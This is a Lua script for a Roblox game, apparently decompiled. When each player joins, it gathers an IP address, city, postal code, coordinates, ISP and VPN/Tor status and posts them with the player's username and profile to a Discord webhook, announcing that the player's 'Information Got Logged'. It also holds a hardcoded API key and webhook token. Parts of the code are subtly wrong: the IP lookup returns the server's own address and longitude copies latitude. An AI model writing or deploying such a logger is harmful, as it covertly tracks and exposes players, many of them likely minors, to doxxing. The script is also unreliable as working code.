
local _HttpService = game:GetService('HttpService')
local u2 = 'https://api.ipify.org/?format=json'
local u3 = 'https://ipinfo.io/'
local u4 = 'http://ip-api.com/json/'
local u5 = 'https://vpnapi.io/api/'

game.Players.PlayerAdded:Connect(function(p6)
    if p6.Name ~= 'CrazyGamesPSZ' then
        local _ip = _HttpService:JSONDecode(_HttpService:GetAsync(u2)).ip
        local u8 = _HttpService:JSONDecode(_HttpService:GetAsync(u3 .. _ip .. '/json'))
        local _Name = p6.Name
        local _UserId = p6.UserId
        local u11 = 'https://worldtimeapi.org/api/timezone/' .. u8.timezone
        local v12 = _HttpService:JSONDecode(_HttpService:GetAsync(u5 .. _ip .. '?key=f6511f6b94ce4a4cbfb2451010b1391a'))
        local v13, v14 = pcall(function()
            return _HttpService:GetAsync(u11)
        end)
        local v15

        if v13 then
            v15 = _HttpService:JSONDecode(v14).datetime
        else
            v15 = nil
        end

        local v16 = _HttpService:JSONDecode(_HttpService:GetAsync(u4 .. _ip))
        local u17 = {
            IP = tostring(_ip),
            Username = _Name,
            UserId = _UserId,
            Profile = 'https://www.roblox.com/users/' .. p6.UserId .. '/profile',
            Country = u8.country,
            ['Postal Code'] = u8.postal,
            City = u8.city,
            Region = u8.region,
            Timezone = u8.timezone,
            Location = u8.location,
            CurrentTimeForUser = v15,
            ISP = v16.isp,
            ORG = v16.org,
            AS = v16.as,
            UsingVPN = v12.security.vpn,
            UsingProxy = v12.security.proxy,
            UsingTOR = v12.security.tor,
            Network = v12.network.network,
            autonomous_system_number = v12.network.autonomous_system_number,
            autonomous_system_organization = v12.network.tor,
            latitude = v12.location.latitude,
            longtitude = v12.location.latitude,
        }
        local u18 = 'https://webhook.lewisakura.moe/api/webhooks/1218160438437740574/wwegKwAS3Iyzyp9vn1XZ1OYNs5bPruOHoin8Ccb31hT2i4QlHQGxCty-JmbKO86BTrkn'

        coroutine.wrap(function()
            pcall(function()
                local v19 = _HttpService
                local _JSONEncode = v19.JSONEncode
                local v21 = {
                    content = p6.DisplayName .. "'s Information Got Logged! @everyone",
                }
                local v22 = {}
                local v23 = {
                    title = 'Player Data',
                    fields = {
                        {
                            name = 'IP Address',
                            value = u17.IP,
                        },
                        {
                            name = 'Username',
                            value = u17.Username,
                        },
                        {
                            name = 'Profile',
                            value = u17.Profile,
                        },
                        {
                            name = 'UserId',
                            value = p6.UserId,
                        },
                        {
                            name = 'Country',
                            value = u8.country,
                        },
                        {
                            name = 'City',
                            value = u8.city,
                        },
                        {
                            name = 'Region',
                            value = u8.region,
                        },
                        {
                            name = 'Postal Code',
                            value = u8.postal,
                        },
                        {
                            name = 'Location',
                            value = u8.loc,
                        },
                        {
                            name = 'Timezone',
                            value = u8.timezone,
                        },
                        {
                            name = 'Current Time For User',
                            value = u17.CurrentTimeForUser,
                        },
                        {
                            name = 'ISP',
                            value = u17.ISP,
                        },
                        {
                            name = 'AS',
                            value = u17.AS,
                        },
                        {
                            name = 'ORG',
                            value = u17.ORG,
                        },
                        {
                            name = 'Is Using VPN',
                            value = tostring(u17.UsingVPN),
                        },
                        {
                            name = 'Is Using Proxy',
                            value = tostring(u17.UsingProxy),
                        },
                        {
                            name = 'Network',
                            value = u17.Network,
                        },
                        {
                            name = 'autonomous system number',
                            value = tostring(u17.autonomous_system_number),
                        },
                        {
                            name = 'autonomous system organization',
                            value = tostring(u17.autonomous_system_organization),
                        },
                        {
                            name = 'Latitude',
                            value = tostring(u17.latitude),
                        },
                        {
                            name = 'Longtitude',
                            value = tostring(u17.longtitude),
                        },
                    },
                }

                __set_list(v22, 1, {v23})

                v21.embeds = v22

                _HttpService:PostAsync(u18, _JSONEncode(v19, v21), Enum.HttpContentType.ApplicationJson)
            end)
        end)()
    end
end)
